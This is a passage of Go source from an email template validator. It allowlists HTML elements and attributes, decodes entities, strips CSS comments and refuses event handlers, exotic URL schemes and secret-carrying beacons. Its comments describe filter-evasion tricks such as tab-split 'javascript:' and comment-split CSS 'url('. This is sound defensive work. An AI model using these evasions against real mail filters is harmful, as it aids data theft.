		return 0, guardRefusal("<%s> is never closed", elem)
	}
	content := doc[from : from+idx]
	if elem == "style" {
		if err := checkEmailCSS("a <style> block", content); err != nil {
			return 0, err
		}
	} else if containsSecretPlaceholder(content) {
		return 0, guardRefusal("<%s> would carry a live secret", elem)
	}
	return scanEndTag(doc, from+idx)
}

// scanStartTag parses a start tag, checking the element and every attribute.
func scanStartTag(doc string, i int) (string, int, error) {
	elem, p := scanName(doc, i+1)
	if elem == "" {
		return "", 0, guardRefusal("a tag has no element name")
	}
	if !allowedEmailElements[elem] {
		return "", 0, guardRefusal("<%s> is not on the email template allowlist. An email body may "+
			"only use the layout and text elements a mail client renders, never one that fetches, "+
			"scripts or navigates on its own", elem)
	}
	for {
		p = skipASCIISpace(doc, p)
		if p >= len(doc) {
			return "", 0, guardRefusal("the tag <%s> is never closed", elem)
		}
		if doc[p] == '>' {
			return elem, p + 1, nil
		}
		if doc[p] == '/' {
			if p+1 < len(doc) && doc[p+1] == '>' {
				return elem, p + 2, nil
			}
			return "", 0, guardRefusal("a stray '/' separates attributes on <%s>; mail clients read "+
				"what follows it as an attribute and this walker will not guess which", elem)
		}
		name, q := scanName(doc, p)
		if name == "" {
			return "", 0, guardRefusal("<%s> carries something this walker cannot read as an "+
				"attribute name, at %q", elem, clip(doc[p:]))
		}
		p = skipASCIISpace(doc, q)
		value := ""
		if p < len(doc) && doc[p] == '=' {
			var err error
			if value, p, err = scanAttrValue(doc, skipASCIISpace(doc, p+1)); err != nil {
				return "", 0, err
			}
		}
		if err := checkEmailAttribute(elem, name, value); err != nil {
			return "", 0, err
		}
	}
}

func scanAttrValue(doc string, i int) (string, int, error) {
	if i >= len(doc) {
		return "", 0, guardRefusal("an attribute value runs past the end of the document")
	}
	if q := doc[i]; q == '"' || q == '\'' {
		end := strings.IndexByte(doc[i+1:], q)
		if end < 0 {
			return "", 0, guardRefusal("an attribute value is never closed")
		}
		return doc[i+1 : i+1+end], i + end + 2, nil
	}
	j := i
	for j < len(doc) && !isUnquotedValueEnd(doc[j]) {
		j++
	}
	if j == i {
		return "", 0, guardRefusal("an attribute has an empty unquoted value")
	}
	return doc[i:j], j, nil
}

// checkEmailAttribute applies the attribute allowlist and the secret policy.
func checkEmailAttribute(elem, rawName, rawValue string) error {
	name := strings.ToLower(rawName)
	if strings.HasPrefix(name, "on") && len(name) > 2 {
		return guardRefusal("the event handler %q on <%s> is not allowed in an email template", name, elem)
	}
	if !globalEmailAttributes[name] && !elementEmailAttributes[elem][name] {
		return guardRefusal("the attribute %q on <%s> is not on the email template allowlist", name, elem)
	}
	value := decodeHTMLEntities(rawValue)
	isURL := urlEmailAttributes[elem] == name
	if containsSecretPlaceholder(value) && !(isURL && strings.TrimSpace(value) == phURL) {
		return guardRefusal("%s=%q on <%s> would carry a live token, code or link into a value the "+
			"mail client resolves. The configured link may be used whole and nothing else may be "+
			"used at all: this is the beacon the validator exists to stop", name, clip(rawValue), elem)
	}
	if name == "style" {
		return checkEmailCSS(fmt.Sprintf("the style attribute on <%s>", elem), value)
	}
	if isURL {
		return checkEmailURL(elem, name, value)
	}
	return nil
}

// checkEmailURL constrains a URL the mail client will resolve. A URL that is
// constant across both canary renders cannot encode a secret -- guardTemplate
// has already established that -- so a hardcoded absolute http(s) target is
// allowed, and everything whose scheme a mail client might act on is not.
func checkEmailURL(elem, attr, value string) error {
	// Mail clients strip tab, newline and carriage return from a URL before
	// resolving it, which is how java\tscript: becomes javascript:.
	u := strings.TrimSpace(strings.NewReplacer("\t", "", "\n", "", "\r", "").Replace(value))
	if u == phURL {
		return nil
	}
	if u == "" {
		return guardRefusal("%s on <%s> is empty; mail clients resolve an empty URL against the message itself", attr, elem)
	}
	lower := strings.ToLower(u)
	switch {
	case strings.HasPrefix(lower, "https://"), strings.HasPrefix(lower, "http://"):
		return nil
	case elem == "a" && strings.HasPrefix(lower, "mailto:"):
		return nil
	case elem == "img" && strings.HasPrefix(lower, "cid:"):
		return nil
	default:
		return guardRefusal("%s=%q on <%s> is neither the configured link nor an absolute http(s) "+
			"address. A relative or exotic-scheme target in an email resolves somewhere the "+
			"operator did not choose", attr, clip(value), elem)
	}
}

// checkEmailCSS refuses CSS that can fetch, import or script. Comments are
// removed first because u/*x*/rl( is a url token to a CSS parser.
func checkEmailCSS(where, css string) error {
	if containsSecretPlaceholder(css) {
		return guardRefusal("%s would carry a live token, code or link into CSS, which can fetch", where)
	}
	folded := strings.ToLower(stripCSSComments(css))
	for _, bad := range forbiddenCSSSubstrings {
		if strings.Contains(folded, bad) {
			return guardRefusal("%s contains %q; CSS in an email may set presentation and may not "+
				"reference anything off the message", where, bad)
		}
	}
	return nil
}

// stripCSSComments removes CSS comments by closing the gap rather than by
// leaving a space. A CSS tokeniser treats a comment as a token boundary, so
// u/*x*/rl( is two idents and not a url token -- joining is the stricter
// reading of the two and refuses the construct either way. An unterminated
// comment runs to the end of the stylesheet, as it does in a real parser.
func stripCSSComments(css string) string {
	var b strings.Builder
	for {
		start := strings.Index(css, "/*")
		if start < 0 {
			b.WriteString(css)
			return b.String()
		}
		b.WriteString(css[:start])
		end := strings.Index(css[start+2:], "*/")
		if end < 0 {
			return b.String()
		}
		css = css[start+2+end+2:]
	}
}

// decodeHTMLEntities resolves the character references a mail client resolves
// before it acts on an attribute value, so the checks run on what the client
// sees rather than on what the author typed.
func decodeHTMLEntities(s string) string {
	if !strings.Contains(s, "&") {
		return s
	}
	var b strings.Builder
	for i := 0; i < len(s); {
		if s[i] != '&' {
			b.WriteByte(s[i])
			i++
			continue
		}
		r, width, ok := decodeOneEntity(s[i:])
		if !ok {
			b.WriteByte(s[i])
			i++
			continue
		}
		b.WriteRune(r)
		i += width
	}
	return b.String()
}

var namedEntities = map[string]rune{
	"&amp;": '&', "&lt;": '<', "&gt;": '>', "&quot;": '"',
	"&apos;": '\'', "&#39;": '\'', "&nbsp;": ' ', "&sol;": '/', "&colon;": ':',
	"&Tab;": '\t', "&NewLine;": '\n',
}

// decodeOneEntity decodes the reference at the head of s. The trailing
// semicolon is optional for numeric references because mail clients accept it
// missing, and a check that required it would miss what they resolve.
func decodeOneEntity(s string) (rune, int, bool) {
	for name, r := range namedEntities {
		if strings.HasPrefix(s, name) {
			return r, len(name), true
		}
	}
	if !strings.HasPrefix(s, "&#") {
		return 0, 0, false
	}
	digits, base := s[2:], 10
	if len(digits) > 0 && (digits[0] == 'x' || digits[0] == 'X') {
		digits, base = digits[1:], 16
	}
	end := 0
	for end < len(digits) && isDigitInBase(digits[end], base) {
		end++
	}
	if end == 0 {
		return 0, 0, false
	}
	n, err := strconv.ParseInt(digits[:end], base, 32)
	if err != nil || n <= 0 {
		return 0, 0, false
	}
	width := len(s) - len(digits) + end
	if width < len(s) && s[width] == ';' {
		width++
	}
	return rune(n), width, true
}

func isDigitInBase(b byte, base int) bool {
	if base == 16 {
		return b >= '0' && b <= '9' || b >= 'a' && b <= 'f' || b >= 'A' && b <= 'F'
	}
	return b >= '0' && b <= '9'
}

// scanName reads an element or attribute name and lowercases it. The accepted
// shape is deliberately narrower than HTML's: a name this rejects makes the
// walker refuse the template, which is the safe direction.
func scanName(s string, i int) (string, int) {
	if i >= len(s) || !isASCIILetter(s[i]) {
		return "", i
	}
	j := i
	for j < len(s) && (isASCIILetter(s[j]) || s[j] >= '0' && s[j] <= '9' || s[j] == '-') {
		j++
	}
	return strings.ToLower(s[i:j]), j
}

func isASCIILetter(b byte) bool {
	return b >= 'a' && b <= 'z' || b >= 'A' && b <= 'Z'
}

func isASCIISpace(b byte) bool {
	return b == ' ' || b == '\t' || b == '\n' || b == '\r' || b == '\f'
}

func isUnquotedValueEnd(b byte) bool {
	return isASCIISpace(b) || b == '"' || b == '\'' || b == '=' || b == '<' || b == '>' || b == '`'
}

func skipASCIISpace(s string, i int) int {
	for i < len(s) && isASCIISpace(s[i]) {
		i++
	}
	return i
}

func hasPrefixFold(s, prefix string) bool {
	return len(s) >= len(prefix) && strings.EqualFold(s[:len(prefix)], prefix)
}

func indexFold(s, substr string) int {
	for i := 0; i+len(substr) <= len(s); i++ {
		if strings.EqualFold(s[i:i+len(substr)], substr) {
			return i
		}
	}
	return -1
}

// clip shortens a fragment quoted back in a refusal so an error stays readable.
func clip(s string) string {
	const maxQuoted = 60
	if len(s) <= maxQuoted {
		return s
	}
	return s[:maxQuoted] + "..."
}
